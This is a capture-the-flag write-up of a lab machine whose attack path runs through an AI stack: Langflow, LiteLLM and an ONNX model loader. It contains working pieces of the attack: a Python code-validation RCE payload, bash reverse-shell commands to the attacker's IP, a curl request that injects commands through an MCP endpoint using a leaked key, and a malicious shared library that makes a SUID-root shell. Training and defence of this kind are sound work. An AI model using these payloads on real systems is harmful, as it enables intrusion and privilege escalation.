---
title: Spindle
description: An AI-stack box — Langflow pre-auth RCE drops you in a container, a leaked env var points at an internal LiteLLM gateway, an MCP "test connection" endpoint runs a command on the host, and root falls out of a model-loader that dlopen()s an attacker-supplied ONNX custom op as root.
---

# Spindle

| | |
|---|---|
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Stack** | Langflow → LiteLLM → ONNX model loader |
| **CVEs** | CVE-2026-9198 (Langflow unauth RCE), CVE-2026-42271 (LiteLLM MCP command injection) |
| **Focus** | Version fingerprinting, container pivots via leaked env, reading a service's own API spec |

Spindle is a tour through a modern LLM deployment, and every step is the same move: *identify the exact product and version, then look up what that version lets you do.*

The chain is a ladder of services calling each other. A public **Langflow** instance gives an unauthenticated foothold inside a container. That container's environment quietly reveals a second service — a **LiteLLM** gateway bound to the Docker host — that you were never meant to reach from outside. LiteLLM hands you a command-execution path onto the host itself. And root is the quiet one: a root service watches a file a low user can write, and reloads an ONNX "model" whose manifest can name a **custom op library** — a native `.so` that gets `dlopen()`'d as root.

The whole box in one sentence: three AI services trust each other more than they should, and the last one loads code from a file you control.

---

## Setup

I run a Kali VM under QEMU on my Arch laptop, and I deliberately keep HTB logged out on the VM. That means getting the `.ovpn` config onto the VM without a browser.

This time I did it the lazy-but-portable way — base64 over the clipboard. On the host, in the folder with the config:

```bash
base64 machines_eu-dedivip-4.ovpn
```

Copy that blob, paste it into a file on the VM, and decode it back:

```bash
base64 -d base64_openvpn > machines_eu-dedivip-4.ovpn
md5sum machines_eu-dedivip-4.ovpn   # verify it matches the host copy
```

base64 turns any file into plain copy-paste-safe text, so this works through any clipboard or shell with nothing installed. Then bring the tunnel up (I keep it in its own `tmux` window so I can detach and leave it running):

```bash
sudo openvpn machines_eu-dedivip-4.ovpn
```

| | |
|---|---|
| **Target** | `10.129.248.152` → `spindle.htb` |
| **Attacker** | Kali VM — `tun0` `10.10.16.67` |

---

## Enumeration

### Port scan

A quick scripts-and-version scan first, then a full-port sweep in the background to be sure nothing is hiding.

```bash
sudo nmap -sC -sV 10.129.248.152 -oN nmap_detail.txt
sudo nmap -p- --min-rate 5000 10.129.248.152 -oN nmap_allports.txt
```

Only two ports, and the full sweep confirmed it:

| Port | Service | Detail |
|------|---------|--------|
| 22 | SSH | OpenSSH 10.2p1 (Ubuntu) |
| 80 | HTTP | nginx 1.28.3, redirects to `http://spindle.htb/` |

The redirect hands me the vhost, so into `/etc/hosts` it goes:

```bash
echo '10.129.248.152 spindle.htb' | sudo tee -a /etc/hosts
```

### What is the web app?

`curl spindle.htb` returns a single-page app whose `<title>` is **Langflow** — an open-source visual builder for LLM / agent flows. A named product means the job is no longer "poke around" but "pin the version, then match it to a CVE." Langflow exposes its own API, so I just asked it:

```bash
curl http://spindle.htb/api/v1/version    # {"version":"1.10.0", ... "package":"Langflow"}
curl http://spindle.htb/api/v1/config     # "authz_enabled":false   <-- auth not enforced
```

**Langflow 1.10.0**, with authorization disabled. That's a loud signal.

---

## Foothold — Langflow unauth RCE (CVE-2026-9198)

Langflow 1.10.0 is vulnerable to an unauthenticated remote code execution flaw, and there's a public PoC written against this exact version (Exploit-DB 52675). I always read a downloaded exploit before running it — this one is short and clean, and it's a two-stage trick worth understanding:

1. **`GET /api/v1/auto_login`** — Langflow's auto-login hands back a **superuser token with no credentials**. That's the "unauthenticated" part, and it works because `authz_enabled` is off.
2. **`POST /api/v1/validate/code`** with that token. This endpoint *validates* user-submitted Python by compiling it — and Python evaluates **default argument values at definition time**. So the payload hides the command in a default argument:

```python
def exploit(_=(lambda r: (_ for _ in ()).throw(Exception(f"{r.stdout}{r.stderr}")))(
      __import__('subprocess').run('<CMD>', shell=True, capture_output=True, text=True))):
    pass
```

The command runs during "validation," and its output is thrown as an exception whose message the server returns in the JSON — the error message *is* the exfil channel.

Confirm with a harmless `id` first:

```bash
python3 exploit_52675.txt -u http://spindle.htb -c id
# function.errors: ['uid=1000(user) gid=0(root) groups=0(root)\n']
```

Code execution. One gotcha on the reverse shell: `subprocess.run(shell=True)` uses `/bin/sh` (dash on Ubuntu), which doesn't understand bash's `>&` redirection ("Bad fd number"). Wrap it in `bash -c`:

```bash
# listener (its own tmux window)
nc -lvnp 4444
# trigger
python3 exploit_52675.txt -u http://spindle.htb \
  -c 'bash -c "bash -i >& /dev/tcp/10.10.16.67/4444 0>&1"'
```

```
user@952f7dc9f296:/app$
```

Shell as `user` — and that hex hostname plus `/app` means I'm inside a **Langflow Docker container**, not on the host.

---

## The Pivot — reading the container's environment

The container is a dead end for a quick escape: no Docker socket, no host mounts, no capabilities, standard SUID set, empty `/home`, no flag. On a box like this the most productive first move in any container is to dump its environment — it almost always describes what the container talks to.

```bash
env
```

```
OPENAI_API_KEY=sk-fba04132…[redacted]
OPENAI_API_BASE=http://172.17.0.1:4000/v1
```

`172.17.0.1` is the Docker bridge gateway — from inside a container, that address **is the host**. So Langflow is wired to an OpenAI-compatible service running on the host at port 4000 — something my external nmap never saw because it's only exposed on Docker's internal network. That's the pivot.

```bash
curl -s http://172.17.0.1:4000/health/readiness
# {"status":"healthy","db":"Not connected", ... "litellm_version":"1.83.3"}
```

**LiteLLM 1.83.3**, and `"db":"Not connected"`. No database means LiteLLM can't do per-key roles — the only credential that exists is the **master key**, and the `sk-fba...` key I just found already works against it. So I effectively hold admin on the gateway.

---

## Foothold on the host — LiteLLM MCP command injection (CVE-2026-42271)

### A short detour worth mentioning

LiteLLM 1.83.3 is also vulnerable to a guardrail sandbox-escape RCE (CVE-2026-40217) via `/guardrails/test_custom_code`. I went down that road first and it's a genuine slog — a hand-rolled Python sandbox that blacklists `import`, `open`, `getattr`, dunder attribute names (even inside strings and f-strings), and strips almost every builtin including the exception classes. It's escapable, but it's not the *easy* path. The lesson: before committing to the hard exploit, enumerate **all** of a service's endpoints and pick the softest one.

LiteLLM serves its own Swagger spec, which lists every route and its request body:

```bash
curl -s http://172.17.0.1:4000/openapi.json | python3 -c 'import json,sys;d=json.load(sys.stdin);print("\n".join(p for p in d["paths"] if "mcp" in p.lower()))'
```

### The soft endpoint

Among the MCP routes, two stand out: **`POST /mcp-rest/test/connection`** and `/mcp-rest/test/tools/list`. They take a full MCP server spec **inline** — no database, no persistence — and to "test" a server they connect to it. And a `stdio`-transport MCP server is defined by a **`command` + `args`** that LiteLLM spawns. Testing one *is* command execution on the host (CVE-2026-42271).

So I point a `stdio` server's command at a reverse shell. New listener on 4445 (4444 is busy with the container shell):

```bash
nc -lvnp 4445
```

```bash
curl -s http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-fba04132…[redacted]" \
  -H "Content-Type: application/json" \
  -d '{"server_name":"pwn","transport":"stdio","command":"bash","args":["-c","bash -i >& /dev/tcp/10.10.16.67/4445 0>&1"]}'
```

```
connect to [10.10.16.67] from spindle.htb [10.129.248.152] 43430
litellm@spindle:/opt/litellm$
```

Out of the container and onto the **host** as `litellm`. The host can route to my VPN IP, so the shell comes straight back to the listener.

### User flag

`/home/litellm/user.txt` is group-readable by us:

```bash
cat /home/litellm/user.txt
```

```
[redacted]
```

**User flag captured.**

---

## Privilege Escalation to Root — ONNX custom op loaded as root

`litellm` isn't in sudoers, and the host's two planted `sudo` builds (classic `sudo.ws` 1.9.17p2 and sudo-rs 0.2.13 as the default) are both current — decoys. The real path is a set of world-readable systemd units for a "model loader":

```ini
# spindle-model-loader.path
[Path]
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service

# spindle-model-loader.service  ->  restarts the server below
ExecStart=/bin/systemctl restart spindle-model-server.service

# spindle-model-server.service  (runs as ROOT)
User=root
ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

So: changing `manifest.json` restarts a **root** service. What does that root service do on load? Reading `model_server.py` / `load_model.py`:

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    opts.register_custom_ops_library(str(library))      # <-- dlopen() as root
```

For every `custom_ops` entry it `register_custom_ops_library()` — which **`dlopen()`s that shared object**. A `.so` with a constructor runs native code the instant it's loaded. The only checks are that the manifest `format` is `onnx` and that paths stay inside the package directory. And crucially:

```bash
find /var/lib/spindle -writable
# /var/lib/spindle/models/current/   (owned by litellm)
```

I own the directory the root service reads from. The host even has `gcc`, so I build the payload in place.

```c
// evil.c  — runs as root when dlopen()'d
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void init(void){
    setuid(0); setgid(0);
    system("cp /bin/bash /var/lib/spindle/models/current/rootbash; "
           "chown root:root /var/lib/spindle/models/current/rootbash; "
           "chmod 4755 /var/lib/spindle/models/current/rootbash");
}
```

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/evil.so evil.c

# add  "custom_ops":["evil.so"]  to the manifest; the write itself is the .path trigger
cat > /var/lib/spindle/models/current/manifest.json <<'EOF'
{"name":"spindle-distilgpt2","format":"onnx","model":"model.onnx","custom_ops":["evil.so"],
 "inputs":{"input_ids":[[1,5765,28,318,257]],"attention_mask":[[1,1,1,1,1]],"position_ids":[[0,1,2,3,4]]}}
EOF
```

Writing the manifest fires the `.path` unit → root service restarts → it `dlopen()`s `evil.so` → a SUID-root bash appears.

**One gotcha that cost me a minute:** my first attempt dropped the SUID bash in `/tmp`, and `id` still showed uid 1001. `/tmp` and `/dev/shm` are mounted **`nosuid`**, so the SUID bit is simply ignored there. Putting it on `/` (ext4, suid-capable) — inside the package dir — fixed it.

```bash
/var/lib/spindle/models/current/rootbash -p -c 'id; cat /root/root.txt'
# uid=1001(litellm) gid=1001(litellm) euid=0(root) groups=1001(litellm)
```

```
[redacted]
```

**Root flag captured. Box complete.**

Cleanup: `rm /var/lib/spindle/models/current/{evil.so,rootbash}` and restore the manifest's `custom_ops` to `[]`.

---

!!! example "Conclusion"
    Spindle is one idea repeated at three altitudes: *trust that follows the version, not the identity.* Langflow 1.10.0, LiteLLM 1.83.3 — each foothold came from pinning the exact build and reading what that release allows, never from brute force or guessing. Langflow even prints its version to an unauthenticated API endpoint, and LiteLLM ships its whole route map at `/openapi.json`. The services describe their own weaknesses if you ask them.

    The pivot is the part worth internalising. The container itself had nothing — no socket, no mount, no capability — but one environment variable pointed at an internal service bound to the Docker host gateway, invisible to any external scan. Dumping `env` the moment you land in a container is not a formality; here it was the entire escape. And when that internal service turned out to have both a hard exploit (the guardrail sandbox) and an easy one (the MCP `stdio` test endpoint), the win was enumerating every endpoint before committing — command injection beats a bytecode sandbox break every time it's on the menu.

    Root is the quietest and most realistic step: no memory corruption, no headline CVE. A root service reloads a "model" from a file a low-privileged user can write, and the model format lets the manifest name a native library that gets `dlopen()`'d. That is a supply-chain-shaped bug wearing an ML costume — `torch.load`, pickle, and ONNX custom ops are all the same trap. The `nosuid /tmp` detour is a good habit-former too: SUID only means anything on a filesystem mounted to honour it.

    Defender takeaways: keep AI tooling patched and off the public internet — Langflow and LiteLLM both had exploited RCEs in the wild. Don't let one service's credentials sit in another's environment where any code-exec turns into a pivot. And never let a privileged process load code or config from a path a lesser account can write — the ONNX loader should pin and verify its models, and the model directory should not be owned by the service that merely *consumes* the gateway.
